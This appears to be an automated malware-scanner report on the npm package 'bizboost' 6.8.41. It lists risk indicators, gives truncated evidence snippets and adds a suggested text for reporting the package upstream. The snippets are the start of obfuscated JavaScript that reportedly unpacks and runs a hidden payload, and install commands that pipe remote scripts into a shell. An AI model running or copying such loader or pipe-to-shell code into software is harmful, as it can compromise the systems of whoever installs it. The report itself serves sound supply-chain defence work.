# Suspicious package report: `bizboost` 6.8.41 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `bizboost` |
| Version | `6.8.41` |
| Ecosystem | npm |
| Risk score | 84 / 100 (high) |
| Published | 2026-12-10T00:37:54Z |
| Scanned | 2026-12-11T09:42:24Z |
| Registry page | https://www.npmjs.com/package/bizboost/v/6.8.41 |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 4 files)

  Evidence in `package/dist/auth/PortalAuthClient.js`:

  ```text
  'use strict';(function(_0x338f06,_0x18c9fd){const _0x27459b={_0x36a1c0:0x17f,_0x303e06:0x200,_0x449aa8:0x389,_0x2c9ea0:0x329,_0x5aebbc:0x3de,_0x3c4ce1:0x359,_0x31b87d:0x3d6,_0x5355af:0x40e,_0x61b8e2:…
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/dist/lib/officialInstallCommand.js`:

  ```text
  "use strict";function officialInstallCommand(a,l,t){const e="win32"===t;return"claude"===a?"update"===l?"claude update":e?"irm https://claude.ai/install.ps1 | iex":"curl -fsSL https://claude.ai/insta…
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The npm package `bizboost` version `6.8.41` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 4 files)
- Code downloads a file and then executes it or marks it executable.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fbizboost%406.8.41&package=npm%2Fbizboost%406.8.41
